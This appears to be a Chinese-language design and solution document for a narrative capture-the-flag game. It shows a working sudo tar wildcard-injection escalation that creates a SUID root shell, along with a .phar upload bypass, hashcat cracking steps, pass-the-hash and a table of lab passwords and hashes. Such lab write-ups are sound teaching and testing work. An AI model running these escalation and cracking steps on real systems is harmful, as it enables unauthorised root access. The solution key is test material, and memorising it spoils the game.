操作者（敘事：SYS-4431，sysadmin 跑每晚的 share 快照）把 binary、`-czf`、輸出路徑、來源都釘死了，但用了 sudoers 的萬用字元 `*`。關鍵在 **sudoers 的 `*` 會匹配任何字串、連空白都算**——所以可以在被允許的 `/srv/share/...` 後面再塞額外的 tar 選項，它們會被當成同一條被允許的指令跑。tar 本身是 GTFOBins 上典型「給它額外選項就能 RCE」的 binary（`--checkpoint=N` + `--checkpoint-action=exec=` 會在壓縮途中執行任意指令）：
```bash
cd /tmp
printf '#!/bin/sh\ncp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash\n' > x.sh && chmod +x x.sh
cd /srv/share
sudo /usr/bin/tar -czf /var/backups/cairn/records-x.tgz /srv/share/public \
     --checkpoint=1 --checkpoint-action=exec=/tmp/x.sh
/tmp/rootbash -p        # euid=0(root)
```
推理鏈：`sudo -l` → 認出「來源跟壓縮檔名都是 sudoers glob、而 glob 的 `*` 不限制後面還能接什麼」→ 想到 tar 是 GTFOBins 上的 RCE binary（`--checkpoint-action` / `--to-command` / `--use-compress-program` 任一都行）→ 在被允許的參數後掛上以 root 身份執行的 payload。考的是「看懂一條窄 sudo 規則為什麼其實不窄」，不是找 world-writable 檔案或 PATH 順序。

### 4.7 最終證據（root only）
```bash
cat /root/cairn_disposition_review.txt
```
檔名刻意取成跟其他 CAIRN 文件一致的風格（不叫 `final_*`）。**內容不重講整個陰謀**——acquisition、flash-clone、augmentation 結果玩家此時應該已經自己拼出來了，SPARTAN-II 這個名稱在 4.3 節就已經正式揭露。這份文件是一張未完成的審查表，不附解釋（第二十八輪改寫），玩家要自己推出 LONGSHORE 真正委託的具體問題：SPINDLE 除役檔案檢查把 Farrow（07-B）的低溫懸置單位列入審查清單時，Petrov 在正式審查觸發前私自把保管狀態改成「繼續、無需處理」，未經授權跳過審查——這就是「30 年前的死亡紀錄為什麼在 2547 年被重新處理過」的答案，也是玩家從 Act I 就在追的 transfer_ref 異常真正成因。文件依然**不解答**07-B 是否存活，三方矛盾（casualty log／Kade／低溫轉移授權）永遠沒有標準答案。是最後一塊拼圖，不是一張把全部劇情倒出來的答案卷。

---

## 附錄 A：三台 host 各自的提權路徑（完整列表）

| Host | 立足點 | 提權 |
|---|---|---|
| frontier | upload（只有 `.phar` 繞得過副檔名黑名單 + getimagesize magic-byte bypass，www-data） | 無。root 在這台解鎖不了任何東西，第十三輪把 `sudo -l` NOPASSWD find 跟 `/opt/backup.sh` 群組寫入兩條「打得到但沒有回報」的路都移除了，不留兔子洞 |
| relay | SSH（`sysadmin/Ldgr-Duty#4471`，webmail 信給的，非重用） | 無。理由同上，第十三輪移除了 SUID `spindle-legacy-diag` |
| archive | 合法帳密（`administrator/Records!Access99`）/ SMB（`microfilm`）都能直接拿到大部分內容。**但要 shell（提權必要）就只有一條路**：SMB confidential share 裡的 `cairn_backup_key` 加上封存紀錄 106 裡的通行碼，SSH 密碼認證在這台被關掉了（連 `microfilm` 對 SSH 都無效，只有 Samba 還吃它）——刻意設計，避免靠任何密碼直接跳過 Act III 拿 shell | **sudo tar 萬用字元注入（GTFOBins）**：`sudo -l` 有一條 `NOPASSWD: /usr/bin/tar -czf /var/backups/cairn/records-*.tgz /srv/share/*`，sudoers 的 `*` 連空白都匹配，所以在來源後面掛 `--checkpoint=1 --checkpoint-action=exec=<script>` 就能以 root 執行任意指令 —— **這是主線最終提權，考的是看懂窄 sudo 規則為什麼不窄**（第二十二輪把舊的 cron PATH-hijack 換成這個） |

## 附錄 B：每一組密碼的「合法發現管道」（不需要 brute force）

第二十二輪後各主機密碼不再重用，webmail／RELAY SSH／archive SMB 各一組，而且 webmail 跟 SMB 都不是明文給的、要破 hash。

| 密碼 | 發現管道 |
|---|---|
| `sysadmin/B2-4301-70122611`（**只開 webmail**） | 先上傳 `.phar` 拿 webshell → `cat /opt/webmail/webmail.py` 取得無鹽 MD5 `5c7da212ccd2405e03e3857b5223e504` → 推出登入卡格式後 `hashcat -m 0 -a 3` 破出。 |
| `sysadmin/Ldgr-Duty#4471`（**RELAY SSH**） | frontier webmail inbox "LEDGER Terminal Access"（SYS-4419）那封信明文給 |
| `root/S3cretDB!2024`（relay MariaDB） | frontier webmail inbox 另一封；relay `service_accounts` 沒有這筆但 MariaDB 連線本身就是憑證來源 |
| `backup/bkp_9Vq2-Lr7Tz`（relay 次要 SSH） | relay MariaDB `service_accounts` 表（明文，獨立次要路徑） |
| `sysadmin/microfilm`（**archive SMB**，NT `094a…`） | relay `service_accounts` 的 CAIRN Fileshare 列存 NT hash → `hashcat -m 1000` 破出 `microfilm`，或直接 pass-the-hash |
| CAIRN Records Terminal 帳密（`administrator/Records!Access99`） | relay 檔案系統 `/etc/ledger/sync.conf`（呼應 API record id 5） |
| archive 本機 shell（`cairn_backup_key` RSA 私鑰＋通行碼） | 金鑰在 archive SMB confidential share，通行碼在封存的 record 106；SSH 密碼認證關閉，`microfilm` 對 SSH 也無效 |

## 附錄 C：完整時間軸 / 真相

遊戲現在時間點：**2555 年**。見 `timeline.md`、`truth-map.md`。簡述：SPARTAN-II 代號 2511 年起就在 Section III 內部使用，從一開始核心就是鎖定殖民地兒童、篩選累積出 150 名候選人 → 2516 年殖民地叛亂風險推估是對已在跑的計畫做內部再確認，不是起點 → 2517 年正式 Candidate Acquisition Directive 發出，從 150 人裡選出 75 人（候選人徵召時約 6 歲）→ 用 flash-clone 掩蓋兒童失蹤（當地醫師簽署死亡證明，Castel 在 ONI 端事後審核）→ Reach 訓練（Chief Mendez 主持，CPO Kade 是麾下訓練幹部之一）+ 2525 年 augmentation（死傷不一，Farrow 的結局有三份互相矛盾的來源，永遠不解答）→ 這批人至少從 2547 年起就已經是公開的英雄形象（UNSC 拿來做宣傳），2552 年戰爭結束後只是形象更普及，起源持續保密 → 2547 年舊系統 SPINDLE 退役，資料分流進 LEDGER（一般）與待轉移的 CAIRN staging mirror（機密），Petrov 正式授權整批資料「保留但不公開」，**同一時間他私自把 Farrow/07-B 的低溫懸置單位保管狀態改成「繼續、無需處理」，未經授權跳過了本該觸發的正式審查——這是遊戲真正的終局答案，不是 SPARTAN-II 本身** → LONGSHORE（Nneka Okafor）恰好在同一批 migration 中處理鄰近案件時意外發現 Eli 的異常，又找到一份顯示 Farrow 案在結案數十年後被重新處理過的 index 殘存片段，花約 8 年查證後於 2555 年聯絡玩家，要求玩家查出「誰動了 Farrow 的檔案、為什麼」。
